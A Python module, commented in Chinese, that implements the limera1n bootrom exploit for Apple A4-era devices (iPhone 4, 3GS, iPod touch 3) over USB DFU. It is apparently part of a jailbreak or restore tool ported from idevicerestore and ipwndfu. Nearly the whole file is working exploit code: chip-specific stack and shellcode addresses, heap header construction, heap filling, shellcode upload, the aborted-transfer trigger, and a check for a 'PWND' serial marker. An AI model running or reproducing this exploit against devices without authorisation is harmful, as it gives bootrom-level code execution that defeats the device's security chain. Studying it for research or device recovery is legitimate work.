"""A4（S5L8930）limera1n 引导漏洞的 Python 实现。

流程与 payload 取自 libimobiledevice 的 idevicerestore
（``src/limera1n.c`` / ``src/limera1n_payload.h``，GreenPois0n Syringe 的
limera1n 实现），它只用**同步控制传输**，在 Windows + libusb 上也能用；
ipwndfu 的异步取消写法在 Windows 上容易把设备卡死，所以这里采用
idevicerestore 的时序。

支持的芯片（来自 limera1n.c 的地址常量）：
  * S5L8930（iPhone 4）：max_size=0x2C000, stack=0x8403BF9C, shellcode=0x8402B001
  * S5L8920（iPhone 3GS）：max_size=0x24000, stack=0x84033FA4, shellcode=0x84023001
  * S5L8922（iPod touch 3）：max_size=0x24000, stack=0x84033F98, shellcode=0x84023001

许可证：payload 与流程来自 idevicerestore（LGPL-2.1），见 LICENSE-GPL3.txt /
项目 README 中的来源说明。
"""

from __future__ import annotations

import array
import ctypes
import os
import struct
import time

from . import usbdfu

DATA_DIR = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "data")
PAYLOAD_PATH = os.path.join(DATA_DIR, "limera1n_payload.bin")
IPWNDFU_SHELLCODE_PATH = os.path.join(DATA_DIR, "ipwndfu_shellcode.bin")

# ipwndfu limera1n.py 里 A4 / iBoot-574.4 的常量表（22 项）。
IPWNDFU_CONSTANTS_574_4 = [
    0x84039800, 0x400, 0x84dc, 0x8403C000, 0x4e8d, 0x690d, 0x8402E0E0, 0x90c9,
    0x4c85, 0x84000000, 0x2C000, 0x8402DBCC, 0x3b95, 0x65786563, 0x7469, 0x5A5D,
    0x7451, 0x68, 0x64, 0x412D, 0x46DB, 0x47DB,
]

# idevicerestore/src/limera1n.c 里每个芯片的地址常量
CONFIGS = {
    "8930": {"max_size": 0x2C000, "stack_address": 0x8403BF9C, "shellcode_address": 0x8402B001},
    "8920": {"max_size": 0x24000, "stack_address": 0x84033FA4, "shellcode_address": 0x84023001},
    "8922": {"max_size": 0x24000, "stack_address": 0x84033F98, "shellcode_address": 0x84023001},
}

CHUNK = 0x800
HEADER_FILL = 0xCC
FAKE_FILL = 0xBB

# 保持异步传输的缓冲区和 transfer 存活，避免被 Python GC 回收
_RAW_REFS = []


class ExploitError(Exception):
    pass


def load_payload() -> bytes:
    if not os.path.isfile(PAYLOAD_PATH):
        raise ExploitError(f"缺少 limera1n payload：{PAYLOAD_PATH}")
    with open(PAYLOAD_PATH, "rb") as fp:
        data = fp.read()
    if len(data) != 560:
        raise ExploitError(f"limera1n payload 长度异常：{len(data)}（应为 560）")
    return data


def build_heap_headers(shellcode_address: int, stack_address: int) -> bytes:
    """0x800 字节的堆块头：每 0x40 字节一个块，剩余填 0xCC。"""
    buf = bytearray([HEADER_FILL]) * CHUNK
    for offset in range(0, CHUNK, 0x40):
        struct.pack_into("<4I", buf, offset, 0x405, 0x101,
                         shellcode_address, stack_address)
    return bytes(buf)


def generate_ipwndfu_payload() -> bytes:
    """按 ipwndfu 的 generate_payload() 生成带 PWND 序列号标记的 payload。"""
    if not os.path.isfile(IPWNDFU_SHELLCODE_PATH):
        raise ExploitError(f"缺少 ipwndfu limera1n shellcode：{IPWNDFU_SHELLCODE_PATH}")
    with open(IPWNDFU_SHELLCODE_PATH, "rb") as fp:
        shellcode = fp.read()
    constants = IPWNDFU_CONSTANTS_574_4
    placeholders_offset = len(shellcode) - 4 * len(constants)
    if placeholders_offset <= 0:
        raise ExploitError("ipwndfu shellcode 长度异常")
    for index in range(len(constants)):
        (value,) = struct.unpack_from("<I", shellcode, placeholders_offset + 4 * index)
        if value != 0xBAD00001 + index:
            raise ExploitError("ipwndfu shellcode 占位符不匹配")
    shellcode_address = 0x84000400 + 1
    heap_block = struct.pack("<4I48s", 0x405, 0x101, shellcode_address, 0x8403BF9C,
                             b"\xCC" * 48)
    return (heap_block * 16 + shellcode[:placeholders_offset]
            + struct.pack("<%dI" % len(constants), *constants))


def pwn_ipwndfu(device, log=None) -> str:
    """ipwndfu 的 limera1n 流程（WinUSB/libusb）：提交 0x800 写后异步取消。

    与 Syringe 流程的区别：payload 用 ipwndfu 生成的版本，它会把 DFU 序列号
    改成 ``PWND:[limera1n]``，因此可以直接验证漏洞是否真的触发。
    """
    payload = generate_ipwndfu_payload()
    _ignore(device.ctrl, 0x21, 4, 0, 0, b"", 1000)  # reset counters
    for offset in range(0, len(payload), CHUNK):
        chunk = payload[offset:offset + CHUNK]
        result = device.ctrl(0x21, 1, 0, 0, chunk, 5000)
        if result != len(chunk):
            raise ExploitError(f"发送 ipwndfu payload 失败（已发 {offset}，返回 {result}）")
    try:
        data = device.ctrl(0xA1, 1, 0, 0, 1, 1000)
        if log:
            log.trace(f"读回 1 字节 DFU 缓冲区：{list(data) if data else data}")
    except usbdfu.UsbError as exc:
        raise ExploitError(f"读取 DFU 缓冲区失败：{exc}") from exc

    started = time.time()
    # 0x800 写在 WinUSB 上约 2ms 就完成（全速 USB 数据阶段约 1.4ms）；
    # 10ms 才取消会发现传输已完成，0.5ms 又可能早于数据阶段。取 1ms。
    aborted = _async_write_and_abort(device.device, b"A" * CHUNK,
                                     timeout_ms=10, delay=0.001)
    if log:
        log.trace(f"异步 0x800 写 + 1ms 取消：{'取消成功（传输进行中）' if aborted else '取消未生效（传输已完成或不可用）'}"
                  f"（{time.time() - started:.3f}s）")
    if not aborted:
        raise ExploitError("libusb 异步取消不可用；DFU 需要用 WinUSB/libusb 驱动")

    try:
        device.ctrl(0x21, 2, 0, 0, b"", 10)
        if log:
            log.trace("0x21,2 返回成功（ipwndfu 预期异常）")
    except usbdfu.UsbError:
        if log:
            log.trace("0x21,2 异常（预期：漏洞已跳入 payload）")
    try:
        device.reset()
    except Exception:  # noqa: BLE001
        pass
    device.close()
    time.sleep(0.3)
    device = usbdfu.wait_dfu(timeout=15, prefer_libusb=True)
    # request_image_validation：空 DNLOAD + 3×GETSTATUS + 复位，之后序列号应为 PWND
    _ignore(device.ctrl, 0x21, 1, 0, 0, b"", 1000)
    for _ in range(3):
        _ignore(device.ctrl, 0xA1, 3, 0, 0, 6, 1000)
    try:
        device.reset()
    except Exception:  # noqa: BLE001
        pass
    device.close()
    time.sleep(0.5)
    device = usbdfu.wait_dfu(timeout=15, prefer_libusb=True)
    serial = device.serial()
    device.close()
    if log:
        if "PWND:" in serial:
            log.success(f"limera1n 触发成功，序列号：{serial}")
        else:
            log.warn(f"limera1n 后序列号仍为：{serial}（没有 PWND 标记，漏洞可能未触发）")
    return serial


def _chip_from_serial(serial: str) -> str:
    for chip in ("8930", "8920", "8922"):
        if f"CPID:{chip}" in serial:
            return chip
    if "CPID:" not in serial:
        # 读不到序列号时按用户设备（iPhone 4 / 8930）处理
        return "8930"
    raise ExploitError(f"不支持的芯片：{serial}")


def _ignore(func, *args, **kwargs):
    """libirecovery 对 exploit 过程中的这些请求不检查返回值。"""
    try:
        return func(*args, **kwargs)
    except usbdfu.UsbError:
        return None


def _async_write_and_abort(device, data: bytes, timeout_ms: int = 10,
                           delay: float = 0.002) -> bool:
    """提交 0x21,1 写，并在数据阶段还没传完时取消它。

    C 实现靠 ``timeout=10ms`` 让传输在设备还在收数据时超时中止；Windows 的
    WinUSB 定时器粒度约 15.6ms，同步超时根本来不及触发，所以这里改用 libusb
    异步提交 + 显式取消，确保设备在数据阶段中途看到 abort（limera1n 的触发点）。
    """
    import usb.backend.libusb1 as libusb1

    lib = getattr(libusb1, "_lib", None)
    if lib is None or not hasattr(lib, "libusb_alloc_transfer"):
        return False
    try:
        handle = device._ctx.handle.handle
    except AttributeError:
        return False
    request = array.array(
        "B", struct.pack("<BBHHH", 0x21, 1, 0, 0, len(data)) + bytes(data))
    transfer_ptr = lib.libusb_alloc_transfer(0)
    if not transfer_ptr:
        return False
    transfer = transfer_ptr.contents
    transfer.dev_handle = handle
    transfer.endpoint = 0
    transfer.type = 0            # LIBUSB_TRANSFER_TYPE_CONTROL
    transfer.timeout = timeout_ms
    transfer.buffer = request.buffer_info()[0]
    transfer.length = len(request)
    transfer.user_data = None
    transfer.callback = libusb1._libusb_transfer_cb_fn_p(0)
    transfer.flags = 0
    _RAW_REFS.extend([request, transfer_ptr])
    if lib.libusb_submit_transfer(transfer_ptr) != 0:
        return False
    time.sleep(delay)
    try:
        lib.libusb_cancel_transfer.argtypes = [ctypes.POINTER(libusb1._libusb_transfer)]
        cancel_result = lib.libusb_cancel_transfer(transfer_ptr)
    except Exception:  # noqa: BLE001
        return False
    time.sleep(0.002)
    # 0 = 成功取消（传输当时仍在进行）；非 0 一般是 LIBUSB_ERROR_NOT_FOUND，
    # 说明传输在取消前已经完成，limera1n 的“中途中止”触发点没有发生。
    return cancel_result == 0


def pwn(log=None) -> str:
    """把设备带进 pwned DFU，返回设备序列号。"""
    # 优先用 libusb/WinUSB：limera1n 的 0x800 触发写必须能中途取消，
    # 现代 Apple 驱动做不到（见 appleusb.ctrl_transfer_abort_after 注释）。
    device = usbdfu.wait_dfu(timeout=30, prefer_libusb=True)
    serial = device.serial()
    if log:
        log.info(f"DFU 设备：{serial or '(序列号读不到，按 iPhone 4 / 8930 处理)'}")
    if "PWND:[" in serial:
        if log:
            log.success("设备已经是 pwned DFU，跳过漏洞注入")
        return serial

    chip = _chip_from_serial(serial)
    config = CONFIGS[chip]
    payload = load_payload()
    if log:
        log.important(f"注入 limera1n 漏洞（芯片 {chip}）...")

    from . import appleusb

    if not isinstance(device.device, appleusb.AppleUsbDevice):
        # WinUSB/libusb：用 ipwndfu 的流程（异步取消 + PWND 序列号标记）。
        if os.path.isfile(IPWNDFU_SHELLCODE_PATH):
            if log:
                log.trace("DFU 使用 WinUSB/libusb 驱动，采用 ipwndfu limera1n 流程")
            return pwn_ipwndfu(device, log)

    # 以下是 Apple 官方驱动下的 Syringe 流程：现代驱动（usbaapl64 1.67）的
    # DeviceIoControl 会同步完成整次传输，CancelIo/CancelIoEx 都无法中止它，
    # 因此 limera1n 的触发点在 Apple 驱动上不可用；Windows 10 上要触发漏洞
    # 需要 DFU 用 WinUSB（走上面的 ipwndfu 流程）。
    # 1) 清 DFU 计数/状态（limera1n.c: irecv_reset_counters -> 0x21,4）
    _ignore(device.ctrl, 0x21, 4, 0, 0, b"", 1000)

    # 2) 发送堆块头（0x800）
    headers = build_heap_headers(config["shellcode_address"], config["stack_address"])
    _ignore(device.ctrl, 0x21, 1, 0, 0, headers, 1000)

    # 3) 填充堆（max_size - 3*0x800 字节，每次 0x800 的 0xCC）
    filler = bytes([HEADER_FILL]) * CHUNK
    remaining = config["max_size"] - CHUNK * 3
    for _ in range((remaining + CHUNK - 1) // CHUNK):
        _ignore(device.ctrl, 0x21, 1, 0, 0, filler, 1000)

    # 4) 发送 shellcode（补齐到 0x800）
    shellcode = payload + b"\x00" * (CHUNK - len(payload))
    _ignore(device.ctrl, 0x21, 1, 0, 0, shellcode, 1000)

    # 5) "fake data"：读 0x800（请求 1，IN）到 buf，然后把 buf 原样写回。
    #    注意 C 实现里 irecv_usb_control_transfer 会把读到的数据写进 buf，
    #    所以第二次写回的是设备返回的内容（也就是刚上传的 shellcode），
    #    不是 0xBB；写回的内容会落在溢出位置并被执行。
    buf = bytearray([FAKE_FILL]) * CHUNK
    try:
        data = device.ctrl(0xA1, 1, 0, 0, CHUNK, 1000)
        if isinstance(data, (bytes, bytearray, list)) and data:
            data = bytes(data)[:CHUNK]
            buf[:len(data)] = data
            if log:
                log.trace(f"读回 {len(data)} 字节 DFU 缓冲区：{data[:16].hex()} ...")
    except usbdfu.UsbError:
        if log:
            log.trace("读回 DFU 缓冲区失败，按 0xBB 继续")
    # 关键触发点：在 0x800 写的数据阶段中途中止传输。
    # Apple 官方驱动：10ms 超时 -> CancelIo，正是 libpois0n 的原始行为；
    # libusb/WinUSB：用异步取消模拟同样的中止。
    from . import appleusb

    if isinstance(device.device, appleusb.AppleUsbDevice):
        if log:
            log.trace("Apple 驱动：10ms 超时 + CancelIo（需要旧版 usbaapl64 2017 驱动才会真正 pending）")
        started = time.time()
        result = _ignore(device.ctrl, 0x21, 1, 0, 0, bytes(buf), 10)
        if log:
            log.trace("10ms 触发写："
                      + ("正常完成（当前驱动过新，无法中止传输）" if result is not None
                         else "超时/已取消（数据阶段被中止）")
                      + f"（{time.time() - started:.3f}s）")
    else:
        # libusb/WinUSB：用 timeout=10ms 的同步控制传输；libusb 超时会自己
        # 取消传输，这正是 idevicerestore 在非 Apple 驱动下的写法。
        # （不用 _async_write_and_abort：pyusb 没有后台事件线程，异步传输的
        #  取消/完成需要 libusb_handle_events，容易留下未完成传输把设备卡住。）
        started = time.time()
        result = _ignore(device.ctrl, 0x21, 1, 0, 0, bytes(buf), 10)
        if log:
            log.trace("10ms 触发写（libusb 超时取消）："
                      + ("正常完成" if result is not None else "超时/已取消")
                      + f"（{time.time() - started:.3f}s）")

    # 6) 触发执行（请求 2，长度 0）
    result = _ignore(device.ctrl, 0x21, 2, 0, 0, b"", 1000)
    if log:
        log.trace("0x21,2 执行：" + ("成功" if result is not None else "失败/异常（可能已跳入 payload）"))

    # 7) 与 limera1n.c / idevicerestore 一致：复位 → finish_transfer
    #    （空 DNLOAD + 3 次 GETSTATUS）→ 再复位。finish_transfer 让 payload 的
    #    usb_wait_for_image 结束当前（空的）传输并重新开始等待，DFU 状态回到
    #    IDLE(2)；没有它，设备会停在 DNLOAD-IDLE(5)，只能靠 DFU_ABORT 回到 2，
    #    而 ABORT 可能直接打断 payload 的等待。
    try:
        device.reset()
    except Exception:  # noqa: BLE001
        pass
    _ignore(device.ctrl, 0x21, 1, 0, 0, b"", 1000)
    for _ in range(3):
        _ignore(device.ctrl, 0xA1, 3, 0, 0, 6, 1000)
    try:
        device.reset()
    except Exception:  # noqa: BLE001
        pass
    device.close()
    time.sleep(2.0)  # irecv_reconnect(client, 2)

    # 8) 等设备回到 DFU（状态通常是 dfuDNLOAD-IDLE=5，由 send_buffer 直接续传）
    deadline = time.time() + 15
    while time.time() < deadline:
        try:
            device = usbdfu.wait_dfu(timeout=1, prefer_libusb=True)
        except usbdfu.UsbError:
            device = None
        if device is not None:
            serial = device.serial()
            state = ""
            try:
                state = list(device.ctrl(0xA1, 5, 0, 0, 1))
            except Exception:  # noqa: BLE001
                pass
            device.close()
            if log:
                log.trace(f"limera1n 后设备已回到 DFU（state={state}），等待 iBSS")
            return serial
        if usbdfu.recovery_present():
            raise ExploitError(
                "limera1n 后设备直接进入了恢复模式（普通 iBSS），没有停在等待 iBSS 的 "
                "pwned DFU。请重新进入 DFU 模式再试。")
        time.sleep(0.2)

    raise ExploitError(
        "limera1n 后没有等到 DFU 设备（设备可能已进入恢复模式或 USB 卡住）。"
        "请重新进入 DFU 模式再试。")
